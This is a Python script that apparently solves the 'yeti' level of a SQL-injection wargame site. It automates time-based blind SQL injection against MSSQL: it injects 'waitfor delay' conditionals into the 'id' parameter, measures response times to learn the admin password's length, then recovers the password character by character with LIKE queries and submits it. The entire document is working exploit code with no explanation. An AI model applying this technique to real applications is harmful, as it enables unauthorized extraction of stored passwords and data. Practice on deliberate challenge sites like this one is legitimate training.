import requests
import string
import time

url = "https://los.rubiya.kr/chall/yeti_e6afc70b892148ced2d1e063c1230255.php"

def req(id, pw=''):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID': 'raf4svd9bun5g2r0sr3r9fh23v'})

    return res.text

def leak(payload):
    start = time.time()
    req(f"'\nif {payload} waitfor delay '0:0:0' else waitfor delay '0:0:3'--")
    end = time.time()

    return (end - start) < 2.5

length = 0

while True:
    print("Trying:", length)

    if leak(f"(select len(pw) from prob_yeti where id='admin')={length}"):
        break

    length += 1

pw = ''
charset = string.digits + string.ascii_lowercase

while len(pw) < length:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f"(select pw from prob_yeti where id='admin') like '{pw}{char}%'"):
            pw += char
            break
    
resp = req('', pw)

if "clear" in resp.lower():
    print("> Success")